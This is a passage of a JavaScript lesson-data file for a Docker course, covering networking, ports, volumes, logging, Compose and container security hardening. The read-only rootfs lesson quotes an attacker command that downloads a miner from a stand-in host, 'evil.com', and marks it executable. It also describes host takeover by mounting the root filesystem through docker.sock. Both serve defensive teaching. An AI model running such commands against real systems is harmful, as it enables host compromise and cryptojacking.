# Inside api: ping db -> ping: bad address 'db'! (No DNS on default bridge!)`,
      description: 'The default `bridge` network lacks automatic container-name DNS resolution, forcing brittle IP hardcoding.'
    },
    theSolution: {
      codeSnippet: `# ✅ USER-DEFINED BRIDGE WITH EMBEDDED DNS (127.0.0.11):
docker network create app-net
docker run -d --name db --network app-net postgres:17
docker run -d --name api --network app-net my-api
# Inside api: postgres://db:5432 resolves automatically via 127.0.0.11!`,
      description: 'Always attach containers to a user-defined bridge network (Compose creates one automatically) for automatic DNS resolution and network isolation.'
    },
    visualSteps: [
      { label: 'Container NET NS', sublabel: 'eth0 inside container', accent: 'cyan' },
      { label: 'veth Virtual Cable', sublabel: 'Bridges container to host docker0/br-*', accent: 'purple' },
      { label: 'Embedded DNS 127.0.0.11', sublabel: 'Resolves service/container names', accent: 'amber' },
      { label: 'Clean Isolation', sublabel: 'Separate networks cannot cross-talk', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🔌', title: 'veth Patch Cord', desc: 'A virtual Ethernet cable with one end inside the container (`eth0`) and one end plugged into the host bridge switch.' },
      { icon: '📖', title: '127.0.0.11 Phonebook', desc: 'Docker’s tiny built-in DNS server translates `db` or `redis` to the current container IP automatically.' },
      { icon: '🧱', title: 'Multi-Network Segmentation', desc: 'Put `api` + `db` on `backend-net` and `nginx` + `api` on `frontend-net` so `nginx` can’t even touch `db`!' },
      { icon: '🤝', title: 'Compose Does This Free', desc: 'Docker Compose creates a dedicated user-defined bridge per project automatically.' }
    ],
    teachingTakeaway: 'Never rely on the default `bridge` network in production or multi-container setups — always use user-defined bridge networks for automatic `127.0.0.11` DNS and segmentation.'
  },

  'host-none-macvlan-overlay': {
    title: 'Why `localhost:5432` Inside a Container Isn’t Your Laptop’s Postgres 🌐',
    emoji: '🌐',
    tagline: 'Bridge vs Host vs None vs Overlay networks, and the `host.docker.internal` lifesaver.',
    storyScenario: 'Every developer hits this on Day 1: Postgres is running on your laptop at `localhost:5432`. You start your API inside Docker pointing at `DATABASE_URL=postgres://localhost:5432`. Instant `ECONNREFUSED`! Why? Because each container has its OWN `NET` namespace, so `localhost` inside the container means **inside that container itself**, NOT your laptop! Use `host.docker.internal` to reach the host, `--network=none` for air-gapped security jobs, or `overlay` for multi-host Swarm/K8s clusters.',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ ECONNREFUSED: CONNECTING TO HOST VIA CONTAINER LOCALHOST:
docker run -e DB_HOST=localhost my-api
# Inside container, localhost = the container's own empty loopback!`,
      description: 'Container loopback (`127.0.0.1`) is isolated from the host machine’s loopback interface.'
    },
    theSolution: {
      codeSnippet: `# ✅ REACHING HOST SERVICES + SPECIAL NETWORK MODES:
# 1. Reach host service from container (Mac/Win native, Linux via host-gateway):
docker run --add-host=host.docker.internal:host-gateway -e DB_HOST=host.docker.internal my-api

# 2. Air-gapped zero-network container (PDF/image untrusted parser!):
docker run --network=none pdf-sanitizer`,
      description: 'Use `host.docker.internal` (`host-gateway` on Linux) to reach host services, `--network=none` for zero-network sandboxing, and `host` mode only when raw NIC performance is needed.'
    },
    visualSteps: [
      { label: 'bridge (Default App)', sublabel: 'Isolated NAT + DNS, best for 95% apps', accent: 'cyan' },
      { label: 'host.docker.internal', sublabel: 'Bridges container -> host machine', accent: 'purple' },
      { label: 'none (Air-Gapped)', sublabel: 'Loopback only, zero network egress!', accent: 'amber' },
      { label: 'host / overlay', sublabel: 'host shares NIC; overlay spans nodes', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏠', title: 'Calling Home From Hotel', desc: 'Inside your hotel room (`NET` namespace), dialing `0` reaches your own room phone (`localhost`), not your house!' },
      { icon: '☣️', title: '--network=none Sandbox', desc: 'Parsing untrusted user uploads? Cut the network cord completely with `--network=none`!' },
      { icon: '🏎️', title: '--network=host', desc: 'Zero NAT overhead (great for Prometheus node-exporter or ultra-low-latency), but loses port isolation.' },
      { icon: '☁️', title: 'Overlay VXLAN', desc: 'Tunnels container packets across multiple physical VMs.' }
    ],
    teachingTakeaway: '`localhost` inside a container is ALWAYS the container itself; use service names on bridge networks, `host.docker.internal` for host services, and `--network=none` for untrusted sandboxes.'
  },

  'port-publishing-iptables': {
    title: 'The `127.0.0.1` Container Trap & Firewall-Bypassing `-p` Ports 🔥',
    emoji: '🔥',
    tagline: 'Why binding to `127.0.0.1:3000` inside a container makes `-p 3000:3000` unreachable — and `-p 5432:5432` exposes DBs past UFW!',
    storyScenario: 'Two infamous port publishing traps: (1) Your Vite/Flask dev server starts on `127.0.0.1:5173` inside the container. You run `docker run -p 5173:5173` and get "Connection Reset"! Why? Because Docker forwards traffic into the container’s `eth0`, NOT its internal loopback `127.0.0.1` — the app MUST listen on `0.0.0.0`! (2) On a Linux VPS with `ufw` firewall blocking port 5432, running `-p 5432:5432` inserts `iptables` NAT rules that BYPASS `ufw` and expose your database to the entire internet! Always bind `-p 127.0.0.1:5432:5432`!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ TWO CLASSIC PORT TRAPS:
# Trap 1: App listens on 127.0.0.1:3000 inside container -> unreachable via -p 3000:3000!
# Trap 2: On VPS: docker run -p 5432:5432 postgres
# Exposes Postgres to 0.0.0.0 (public internet) even with UFW enabled!`,
      description: 'Listening on `127.0.0.1` inside a container blocks published traffic, while bare `-p 5432:5432` binds `0.0.0.0` on the host and bypasses UFW rules.'
    },
    theSolution: {
      codeSnippet: `# ✅ BIND 0.0.0.0 INSIDE CONTAINER, 127.0.0.1 ON HOST:
# Inside container app: server.listen(3000, '0.0.0.0')
# On host:
docker run -d -p 127.0.0.1:5432:5432 postgres:17
# Only localhost / SSH tunnel / Nginx reverse proxy on the host can reach it!`,
      description: 'Listen on `0.0.0.0` inside the container, and explicitly prefix host bindings with `127.0.0.1:` whenever a reverse proxy sits in front.'
    },
    visualSteps: [
      { label: 'App Listens 0.0.0.0', sublabel: 'Accepts traffic arriving on container eth0', accent: 'cyan' },
      { label: 'Host -p 127.0.0.1:P:P', sublabel: 'Binds host loopback only (UFW-safe!)', accent: 'emerald' },
      { label: 'EXPOSE Is Docs Only', sublabel: 'Dockerfile EXPOSE publishes zero ports!', accent: 'purple' },
      { label: 'Reverse Proxy In Front', sublabel: 'Nginx/Caddy handles TLS on 443', accent: 'amber' }
    ],
    realLifeExamples: [
      { icon: '🚪', title: 'Locked Front Door (127.0.0.1 inside)', desc: 'Listening on `127.0.0.1` inside the container ignores visitors knocking on `eth0`.' },
      { icon: '🕳️', title: 'UFW Firewall Bypass', desc: 'Docker’s `DOCKER` iptables chain runs in `PREROUTING`, skipping `UFW` input rules unless you bind `127.0.0.1:`!' },
      { icon: '📝', title: 'EXPOSE Myth', desc: '`EXPOSE 3000` in a Dockerfile does NOT open any port — only `-p` / `ports:` publishes it.' },
      { icon: '🔒', title: 'Internal Services Need No -p', desc: 'If only `api` talks to `postgres` on `app-net`, don’t publish `-p 5432` to the host at all!' }
    ],
    teachingTakeaway: 'Inside containers, listen on `0.0.0.0`; on the host, omit `-p` for internal DBs or bind `127.0.0.1:port:port` so you never bypass your firewall.'
  },

  'volumes-bind-tmpfs': {
    title: 'Named Volumes vs Bind Mounts vs `tmpfs` (And Avoiding Data Wipeouts!) 💾',
    emoji: '💾',
    tagline: 'Where persistent DB files live, why `tmpfs` keeps secrets in RAM, and fixing Mac/Windows bind-mount lag.',
    storyScenario: 'A developer runs `docker run -d postgres:17` WITHOUT a volume, loads 50GB of data, runs `docker rm -f` to upgrade Postgres... and watches 50GB vanish into thin air! Never store state in the container’s ephemeral OverlayFS layer. Use **Named Volumes** (`-v pgdata:/var/lib/postgresql/data`) for databases (survives container upgrades + native Linux I/O speed), **Bind Mounts** (`-v ./src:/app/src`) for live local code editing, and **`tmpfs`** (`--mount type=tmpfs`) for ultra-fast RAM-only secrets/temp files!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ EPHEMERAL DATABASE CONTAINER:
docker run -d --name db postgres:17
# Wait 3 months -> docker rm -f db && docker run postgres:17.2
# Entire production database is GONE!`,
      description: 'Running stateful services without persistent Volumes ties data lifetime to a single container instance.'
    },
    theSolution: {
      codeSnippet: `# ✅ NAMED VOLUME FOR DB + TMPFS FOR RAM SECRETS:
docker run -d --name db \\
  -v pgdata:/var/lib/postgresql/data \\
  --mount type=tmpfs,destination=/run/secrets,tmpfs-size=16m \\
  postgres:17`,
      description: 'Persist databases in Docker Named Volumes, mount local source via Bind Mounts in dev (excluding `node_modules`), and keep ephemeral secrets in RAM via `tmpfs`.'
    },
    visualSteps: [
      { label: 'Named Volume (-v name:/path)', sublabel: 'Docker-managed, fast native I/O, persistent', accent: 'emerald' },
      { label: 'Bind Mount (-v ./host:/app)', sublabel: 'Maps host folder into container (dev mode)', accent: 'cyan' },
      { label: 'tmpfs (--mount type=tmpfs)', sublabel: 'Pure RAM, never touches disk, vanishes on stop', accent: 'purple' },
      { label: 'Anonymous Volume Trap', sublabel: 'Avoid unnamed VOLUMEs that leak disk space', accent: 'amber' }
    ],
    realLifeExamples: [
      { icon: '🗄️', title: 'External Hard Drive (Volume)', desc: 'Unplugging your old laptop (`docker rm`) and plugging the drive into a new laptop keeps all your data.' },
      { icon: '🪟', title: 'Mac/Windows Bind Speed', desc: 'Syncing 80,000 `node_modules` files over a Bind Mount on macOS/Windows is slow — keep `node_modules` in a Named Volume!' },
      { icon: '🧠', title: 'tmpfs RAM Vault', desc: 'Store TLS keys or scratch files in `tmpfs` so they never touch disk.' },
      { icon: '📖', title: 'Read-Only Mount (:ro)', desc: 'Mount config files with `-v ./nginx.conf:/etc/nginx/nginx.conf:ro` so containers cannot tamper with them.' }
    ],
    teachingTakeaway: 'Use Named Volumes for persistent databases, `:ro` Bind Mounts for config/dev code, and `tmpfs` for sensitive in-memory scratch data.'
  },

  'logging-drivers-json-loki': {
    title: 'The 120GB `json-file` Log Bomb That Filled Production Disks 📜',
    emoji: '📜',
    tagline: 'Why Docker’s default logger NEVER rotates logs unless you configure `max-size` and `max-file`.',
    storyScenario: 'Your server suddenly crashes with `No space left on device`. You check your app folder — only 200MB! Where did 120GB of SSD vanish? Docker’s default `json-file` logging driver captures every `console.log()` in `/var/lib/docker/containers/.../*-json.log` with **UNLIMITED** file size by default! Adding `max-size: "20m"` and `max-file: "5"` (or switching to `local` / Fluentd / Loki) caps logs cleanly forever.',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ DEFAULT UNBOUNDED JSON-FILE LOGS:
# Every stdout/stderr line appends forever until root / disk hits 100%!
# Result: Docker daemon & PostgreSQL crash simultaneously!`,
      description: 'Docker’s default `json-file` driver has no size limit, silently consuming entire host disks on chatty services.'
    },
    theSolution: {
      codeSnippet: `# ✅ ROTATED LOGS IN /etc/docker/daemon.json OR COMPOSE:
{
  "log-driver": "local",
  "log-opts": {
    "max-size": "20m",
    "max-file": "5"
  }
}
# Or per-service in compose.yaml: logging: { driver: json-file, options: { max-size: "10m", max-file: "3" } }`,
      description: 'Always configure `max-size` and `max-file` globally in `/etc/docker/daemon.json` (or use the faster compressed `local` driver) and log structured JSON to `stdout`.'
    },
    visualSteps: [
      { label: 'App Logs to stdout', sublabel: '12-Factor structured JSON lines', accent: 'cyan' },
      { label: 'Docker Log Driver', sublabel: 'Captures stdout/stderr streams', accent: 'purple' },
      { label: 'Rotation Caps Active', sublabel: 'max-size: 20m • max-file: 5', accent: 'amber' },
      { label: 'Ship to Loki / ELK', sublabel: 'Zero disk-full outages on host', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🧾', title: 'Infinite Cash Register Tape', desc: 'Without `max-size`, the receipt paper piles up until it bursts out of the store.' },
      { icon: '💨', title: 'local Driver Bonus', desc: 'Docker’s `local` driver compresses rotated logs and enables rotation (100MB max) by default!' },
      { icon: '📢', title: 'Never Log to Files Inside Container', desc: 'Write to `stdout`/`stderr` so `docker logs` and log shippers capture everything without bloating OverlayFS.' },
      { icon: '🔍', title: 'docker logs --tail 100 -f', desc: 'Follow live structured logs effortlessly during debugging.' }
    ],
    teachingTakeaway: 'Never run Docker in production with uncapped default `json-file` logs — set `log-driver: "local"` or `max-size`/`max-file` in `/etc/docker/daemon.json`.'
  },

  // ==================== CHAPTER 4: DOCKER COMPOSE & WORKFLOWS ====================
  'compose-services-profiles': {
    title: 'Compose Stacks, `depends_on: service_healthy` & Profiles 🎼',
    emoji: '🎼',
    tagline: 'Why plain `depends_on: [db]` STILL crashes your API on startup — and how `compose watch` speeds up dev.',
    storyScenario: 'You write `depends_on: [postgres]` in `compose.yaml`, run `docker compose up`, and your API immediately crashes with `ECONNREFUSED postgres:5432`! Why? Plain `depends_on` only waits for the Postgres **container to start**, NOT for Postgres to finish booting and accepting connections! Switching to `depends_on: { db: { condition: service_healthy } }` + a `pg_isready` healthcheck makes Compose wait until Postgres is genuinely ready!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ NAIVE depends_on CRASHES ON COLD START:
services:
  api:
    depends_on:
      - db # Starts API 10ms after db container boots — Postgres isn't ready yet!`,
      description: 'Default `depends_on` only waits for container start (`running`), not application readiness, causing startup crash loops.'
    },
    theSolution: {
      codeSnippet: `# ✅ READINESS-AWARE depends_on + OPTIONAL PROFILES:
services:
  db:
    image: postgres:17-alpine
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U app"]
      interval: 5s
      retries: 5
  api:
    depends_on:
      db:
        condition: service_healthy
  pgadmin:
    image: dpage/pgadmin4
    profiles: ["tools"] # Only starts with: docker compose --profile tools up`,
      description: 'Pair `healthcheck` with `condition: service_healthy` for deterministic startup, and use `profiles` to keep heavy debug tools optional.'
    },
    visualSteps: [
      { label: 'db Boots + Healthcheck', sublabel: 'pg_isready runs every 5s', accent: 'cyan' },
      { label: 'db Marks Healthy ✓', sublabel: 'Compose unlocks dependent services', accent: 'emerald' },
      { label: 'api Starts Cleanly', sublabel: 'Zero startup ECONNREFUSED crashes', accent: 'purple' },
      { label: 'Profiles & Watch', sublabel: 'Optional tools & live rebuild sync', accent: 'amber' }
    ],
    realLifeExamples: [
      { icon: '🚦', title: 'Green Light vs Engine Start', desc: 'Plain `depends_on` goes the instant the car key turns; `service_healthy` waits until the engine warms up and passes checks.' },
      { icon: '🧰', title: 'Compose Profiles', desc: 'Keep `pgadmin`, `mailhog`, or `jaeger` in `profiles: ["debug"]` so normal `docker compose up` stays lean.' },
      { icon: '👀', title: 'docker compose watch', desc: 'Modern Compose syncs code changes or triggers rebuilds automatically when `package.json` changes!' },
      { icon: '📄', title: 'compose.yaml Standard', desc: 'Modern Compose uses `compose.yaml` (no obsolete `version: "3.8"` key needed!).' }
    ],
    teachingTakeaway: 'Always use `condition: service_healthy` with real `healthcheck` probes in `compose.yaml`, and organize optional dev tools under `profiles`.'
  },

  'compose-env-secrets': {
    title: 'Compose `.env` Precedence & File-Based Secrets 🔐',
    emoji: '🔐',
    tagline: 'Why `ENV DB_PASS=123` in `docker inspect` is readable by everyone, and how Compose `secrets:` fix it.',
    storyScenario: 'Beginners confuse TWO completely different `.env` mechanisms in Docker Compose: (1) `.env` in your folder substitutes `${VAR}` placeholders *inside* `compose.yaml`, whereas `env_file:` injects variables *into* the container! Even worse, dumping database passwords into `environment:` makes them visible in `docker inspect` and crash dumps. Use Compose `secrets:` (mounted as read-only files at `/run/secrets/db_password`)!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ PLAINTEXT PASSWORDS IN ENVIRONMENT VARIABLES:
services:
  db:
    environment:
      POSTGRES_PASSWORD: super_secret_password # Visible in docker inspect & logs!`,
      description: 'Environment variables leak easily via `docker inspect`, child process dumps, and debug endpoints.'
    },
    theSolution: {
      codeSnippet: `# ✅ COMPOSE FILE-BASED SECRETS (/run/secrets/...):
services:
  db:
    image: postgres:17-alpine
    environment:
      POSTGRES_PASSWORD_FILE: /run/secrets/db_pass
    secrets:
      - db_pass
secrets:
  db_pass:
    file: ./secrets/db_pass.txt`,
      description: 'Mount sensitive credentials as `/run/secrets/*` files (supported natively via `*_FILE` env vars in Postgres, Redis, and MySQL official images).'
    },
    visualSteps: [
      { label: 'Folder .env File', sublabel: 'Substitutes ${TAG} inside compose.yaml', accent: 'cyan' },
      { label: 'env_file: Directive', sublabel: 'Injects non-secret config into container', accent: 'purple' },
      { label: 'secrets: Block', sublabel: 'Mounts credential at /run/secrets/...', accent: 'amber' },
      { label: '*_FILE Convention', sublabel: 'App/DB reads secret safely from file', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🪪', title: 'Name Tag vs Locked Envelope', desc: 'Env vars are pinned to your shirt (`docker inspect`); file secrets live inside a locked pocket (`/run/secrets`).' },
      { icon: '🐘', title: 'Official *_FILE Support', desc: 'Official Postgres/MySQL/WordPress images check `POSTGRES_PASSWORD_FILE` out of the box!' },
      { icon: '🔀', title: 'Precedence Rule', desc: 'Shell env vars override `.env` file vars during `compose.yaml` interpolation.' },
      { icon: '🚫', title: 'Gitignore Secrets!', desc: 'Commit `.env.example`, NEVER commit `.env` or `./secrets/*.txt`!' }
    ],
    teachingTakeaway: 'Separate non-sensitive config (`env_file`) from sensitive credentials (`secrets:` mounted under `/run/secrets/`), and never commit `.env` or secret files.'
  },

  'healthchecks-restart-policies': {
    title: '`HEALTHCHECK` Probes & `restart: unless-stopped` ❤️‍🩹',
    emoji: '❤️‍🩹',
    tagline: 'Why a container with a deadlocked event loop still looks `Up` to Docker unless you define a `HEALTHCHECK`.',
    storyScenario: 'Your Node or Python container is technically still running (`Up 3 hours`), yet its database pool deadlocked 20 minutes ago and every request hangs forever! Without a `HEALTHCHECK`, Docker happily reports `Up`! Adding a lightweight `HEALTHCHECK` hitting `/healthz` lets Compose/Swarm detect `unhealthy` containers — and setting `restart: unless-stopped` ensures containers auto-recover after host reboots!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ NO HEALTHCHECK + NO RESTART POLICY:
# Host reboots at 3 AM for kernel security patch -> ALL containers stay stopped!
# Or app freezes -> Docker still marks status as "Up"!`,
      description: 'Without restart policies, containers stay dead after crashes or host reboots; without `HEALTHCHECK`, frozen apps still look healthy.'
    },
    theSolution: {
      codeSnippet: `# ✅ HEALTHCHECK WITH start_period + RESTART POLICY:
services:
  api:
    image: my-api:1.0
    restart: unless-stopped
    healthcheck:
      test: ["CMD", "node", "-e", "fetch('http://127.0.0.1:3000/healthz').then(r=>process.exit(r.ok?0:1)).catch(()=>process.exit(1))"]
      interval: 15s
      timeout: 3s
      start_period: 20s # Grace window while app boots!
      retries: 3`,
      description: 'Use lightweight native health checks (no need to install `curl` in Distroless!), set `start_period` for slow boots, and pick `unless-stopped` or `on-failure`.'
    },
    visualSteps: [
      { label: 'start_period Grace', sublabel: 'Failures ignored during boot warmup', accent: 'cyan' },
      { label: 'Periodic Probe', sublabel: 'Runs every 15s with strict 3s timeout', accent: 'purple' },
      { label: '3 Failures -> Unhealthy', sublabel: 'Signals orchestrator / depends_on', accent: 'amber' },
      { label: 'restart: unless-stopped', sublabel: 'Survives crashes & host reboots cleanly', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '💓', title: 'Pulse Check vs Breathing', desc: 'Process PID alive != app actually serving HTTP requests; `HEALTHCHECK` tests the real pulse.' },
      { icon: '🪶', title: 'Zero-Curl Probe', desc: 'Use `node -e` or `python -c` (or a tiny compiled `/healthcheck` binary) so you don’t bloat slim images with `curl`!' },
      { icon: '🔁', title: 'unless-stopped vs always', desc: '`always` restarts even containers you manually ran `docker stop` on after a daemon restart; `unless-stopped` respects manual stops!' },
      { icon: '⚡', title: 'Keep /healthz Fast', desc: 'Don’t run heavy SQL queries inside a 5-second healthcheck!' }
    ],
    teachingTakeaway: 'Always configure `restart: unless-stopped` for long-running Compose services and write fast, curl-free `HEALTHCHECK` probes with an appropriate `start_period`.'
  },

  'dev-containers-hot-reload': {
    title: 'DevContainers, `node_modules` Shadowing & Production Overrides 💻',
    emoji: '💻',
    tagline: 'Why `volumes: [".:/app"]` accidentally wipes out the container’s Linux `node_modules` — and the anonymous volume fix.',
    storyScenario: 'You build a dev container that runs `npm install` into `/app/node_modules`. Then in `compose.yaml` you add `volumes: [".:/app"]` for hot-reloading... and your app crashes with `Cannot find module "express"`! Why? Mounting your local `./` folder OVER `/app` hides the container’s `/app/node_modules` with your empty (or macOS-compiled!) host folder! Adding `- /app/node_modules` (an anonymous/named volume) punches a hole so the container keeps its own Linux dependencies!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ BIND MOUNT HIDING CONTAINER DEPENDENCIES:
services:
  web:
    volumes:
      - .:/app # Overwrites /app/node_modules with host macOS/Windows binaries!`,
      description: 'Mounting the project root over `/app` shadows container-installed dependencies and introduces native binary OS mismatches.'
    },
    theSolution: {
      codeSnippet: `# ✅ SHADOW-PROOF DEV MOUNT + OVERRIDE PATTERN:
services:
  web:
    volumes:
      - ./src:/app/src          # Mount ONLY source code (fastest!)
      - web_node_modules:/app/node_modules # Preserve Linux native modules!
# Or split compose.yaml (base) + compose.prod.yaml (hardened)!`,
      description: 'Mount only `src/` (or preserve `/app/node_modules` in a volume), and separate dev mounts from production via `compose.prod.yaml` overrides or `compose watch`.'
    },
    visualSteps: [
      { label: 'Mount ./src Only', sublabel: 'Fastest hot reload, minimal file watch', accent: 'cyan' },
      { label: 'Preserve node_modules', sublabel: 'Linux binaries stay inside volume', accent: 'purple' },
      { label: 'compose.yaml + Override', sublabel: 'Dev mounts never leak into prod', accent: 'amber' },
      { label: 'DevContainers Standard', sublabel: 'Identical IDE + tools for whole team', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🕳️', title: 'The Volume Punch-Through', desc: 'Mounting `.:/app` AND `vol:/app/node_modules` lets the container keep Linux-compiled packages inside `node_modules`.' },
      { icon: '⚡', title: '10x Faster Mac/Win Dev', desc: 'Mounting only `./src:/app/src` instead of `.:/app` avoids watching 50,000 files on macOS/Windows.' },
      { icon: '🤝', title: 'devcontainer.json', desc: 'Commit `.devcontainer/` so new hires open VS Code with exact Node/Postgres/Docker versions in 60 seconds.' },
      { icon: '🔀', title: 'Multi-File Compose', desc: '`docker compose -f compose.yaml -f compose.prod.yaml up -d` keeps prod clean.' }
    ],
    teachingTakeaway: 'Never let a host `.:/app` bind mount shadow container-compiled `node_modules`/`.venv`; mount `./src` cleanly or keep dependencies in a dedicated volume.'
  },

  // ==================== CHAPTER 5: SECURITY HARDENING & SCANNING ====================
  'non-root-rootless-docker': {
    title: 'Why Running as `root` (UID 0) Inside Containers Is Playing With Fire 🔥',
    emoji: '🔥',
    tagline: 'Non-root `USER`, `--user`, and Rootless Docker: shrinking container-escape blast radius to near zero.',
    storyScenario: 'By default, Docker runs your app inside the container as **`root` (UID 0)**! "Who cares? It’s inside a container!" Wait: UID 0 inside the container is the EXACT SAME UID 0 as `root` on the host Linux kernel! If a zero-day container escape or a misconfigured bind mount (`/var/run/docker.sock` or `/etc`) happens, an attacker inside your Node app instantly owns `root` on the entire host server! Adding `USER node` (or `USER 10001:10001`) shuts that door!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ DEFAULT ROOT (UID 0) CONTAINER:
FROM node:22-alpine
WORKDIR /app
COPY . .
CMD ["node", "server.js"]
# Runs as root (UID 0)! One RCE + mount misconfig = full host root compromise!`,
      description: 'Running containers as UID 0 violates least privilege and turns container escapes or host volume mounts into instant host-root takeovers.'
    },
    theSolution: {
      codeSnippet: `# ✅ DEDICATED NON-ROOT USER + OWNED WORKDIR:
FROM node:22-alpine
WORKDIR /app
RUN addgroup -S appgrp && adduser -S appuser -G appgrp
COPY --chown=appuser:appgrp --from=builder /app/dist ./dist
USER appuser
CMD ["node", "dist/server.js"]
# Bonus: Distroless even provides a built-in 'USER nonroot' (UID 65532)!`,
      description: 'Create an unprivileged user (or use built-in `node` / `nonroot` 65532), `chown` app files, and switch to `USER` before `CMD`.'
    },
    visualSteps: [
      { label: 'Create Unprivileged User', sublabel: 'UID 10001 / nonroot (65532)', accent: 'cyan' },
      { label: 'COPY --chown=user:grp', sublabel: 'App owns only what it must read', accent: 'purple' },
      { label: 'USER nonroot', sublabel: 'Drops UID 0 before CMD starts', accent: 'amber' },
      { label: 'Rootless Daemon / K8s', sublabel: 'runAsNonRoot: true enforced!', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🔑', title: 'Master Key vs Guest Key', desc: 'Why give a web server the master building key (UID 0) when it only needs to listen on port 3000?' },
      { icon: '🔌', title: 'Ports < 1024 Note', desc: 'Non-root processes listen on unprivileged ports like `3000`/`8080` (not `80`/`443`), and Docker maps `-p 80:3000` cleanly!' },
      { icon: '🐳', title: 'Rootless Docker / Podman', desc: 'Runs the container engine itself without root privileges via `user_namespaces`.' },
      { icon: '✅', title: 'Verify Live', desc: 'Run `docker exec my-app id` — if it prints `uid=0(root)`, fix your Dockerfile!' }
    ],
    teachingTakeaway: 'Always set a non-root `USER` (like `USER 65532` or `USER node`) in every production Dockerfile, and listen on ports `>= 1024`.'
  },

  'capabilities-seccomp-apparmor': {
    title: 'Stripping Superpowers: `--cap-drop=ALL`, Seccomp & AppArmor 🛡️',
    emoji: '🛡️',
    tagline: 'Why your REST API container has zero business holding kernel capabilities like `CAP_NET_RAW` or `CAP_SYS_ADMIN`.',
    storyScenario: 'Even with Docker defaults, containers receive ~14 Linux Kernel Capabilities (like `CAP_NET_RAW` for crafting raw packets or `CAP_CHOWN`). Does your React SSR or Express API need to craft raw network packets? Never! Dropping ALL capabilities (`--cap-drop=ALL`) and adding back ONLY what’s strictly needed (usually nothing!) + keeping Docker’s default **Seccomp** profile (which blocks 44+ dangerous syscalls like `reboot`, `kexec_load`, `mount`) leaves attackers completely boxed in!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ RUNNING WITH --privileged OR DEFAULT CAPABILITIES:
docker run --privileged -d my-api
# --privileged gives EVERY kernel capability + disables Seccomp + exposes /dev!
# Literally hands attackers full host control!`,
      description: '`--privileged` disables virtually all container isolation; leaving unused default capabilities widens kernel exploit surfaces.'
    },
    theSolution: {
      codeSnippet: `# ✅ LEAST-PRIVILEGE CAPABILITIES + SECCOMP:
# In compose.yaml:
services:
  api:
    image: my-api:1.0
    cap_drop:
      - ALL
    # Only add back if strictly needed (e.g. NET_BIND_SERVICE for port 80)
    security_opt:
      - no-new-privileges:true`,
      description: 'Drop all Linux capabilities (`cap_drop: [ALL]`), never run `--privileged` in production, and keep Seccomp/AppArmor enabled.'
    },
    visualSteps: [
      { label: 'cap_drop: [ALL]', sublabel: 'Strips all 41 Linux capabilities', accent: 'cyan' },
      { label: 'Add Back Minimal Only', sublabel: 'Most web APIs need ZERO caps!', accent: 'purple' },
      { label: 'Seccomp Syscall Filter', sublabel: 'Blocks ~44 dangerous kernel syscalls', accent: 'amber' },
      { label: 'AppArmor / SELinux MAC', sublabel: 'Mandatory access control on host paths', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🦸', title: 'Taking Away Unused Superpowers', desc: 'A bank clerk doesn’t need launch codes (`CAP_SYS_ADMIN`); drop all caps first, grant only what’s required.' },
      { icon: '🚫', title: 'Never --privileged', desc: 'Using `--privileged` to "fix a permission error" is like removing your front door because the key stuck.' },
      { icon: '🧱', title: 'Seccomp Default', desc: 'Docker’s built-in Seccomp profile already blocks dangerous syscalls like `ptrace` and `mount` automatically.' },
      { icon: '📡', title: 'CAP_NET_RAW Removal', desc: 'Dropping `NET_RAW` blocks ARP spoofing and raw packet sniffing inside compromised containers.' }
    ],
    teachingTakeaway: 'Always configure `cap_drop: [ALL]` in Compose/Kubernetes, never use `--privileged`, and keep Docker’s Seccomp & AppArmor profiles active.'
  },

  'readonly-rootfs-no-new-privs': {
    title: '`--read-only` Rootfs & The `/var/run/docker.sock` Trap 🔐',
    emoji: '🔐',
    tagline: 'Stopping malware from downloading binaries or rewriting code inside running containers — and why mounting `docker.sock` equals root.',
    storyScenario: 'Imagine an attacker finds a bug in your API and tries `curl evil.com/miner -o /tmp/x && chmod +x /tmp/x`. If you boot your container with **`--read-only`** (plus a `noexec` `tmpfs` for `/tmp`), the entire root filesystem is immutable — the attacker CANNOT write a single file! Also: never mount `/var/run/docker.sock` into an untrusted web container! Anyone who can talk to `docker.sock` can run `docker run -v /:/host alpine` and own the entire server in 2 seconds!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ WRITABLE ROOTFS + MOUNTED DOCKER SOCKET:
docker run -v /var/run/docker.sock:/var/run/docker.sock web-dashboard
# Any SSRF/RCE inside web-dashboard can spawn a privileged host-root container!`,
      description: 'Writable root filesystems let attackers drop payloads, and mounting `/var/run/docker.sock` grants unrestricted root-equivalent control over the host.'
    },
    theSolution: {
      codeSnippet: `# ✅ IMMUTABLE --read-only ROOTFS + no-new-privileges:
services:
  api:
    image: my-api:1.0
    read_only: true
    tmpfs:
      - /tmp:rw,noexec,nosuid,size=64m
    security_opt:
      - no-new-privileges:true`,
      description: 'Make the container root filesystem `read_only: true`, provide `noexec,nosuid` `tmpfs` for `/tmp`, and block privilege escalation via `no-new-privileges:true`.'
    },
    visualSteps: [
      { label: 'read_only: true', sublabel: 'Immutable / filesystem blocks malware drops', accent: 'cyan' },
      { label: 'tmpfs /tmp (noexec)', sublabel: 'Allows temp writes, blocks executing binaries!', accent: 'purple' },
      { label: 'no-new-privileges:true', sublabel: 'Blocks setuid binary escalation', accent: 'amber' },
      { label: 'Guard docker.sock', sublabel: 'Use read-only socket proxy if ever needed', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🧊', title: 'Frozen Glass Floor', desc: 'With `read_only: true`, attackers can’t even save a script to disk.' },
      { icon: '🚫', title: 'noexec on /tmp', desc: 'Even if an app needs `/tmp` for scratch files, `noexec` refuses to execute any binary placed there!' },
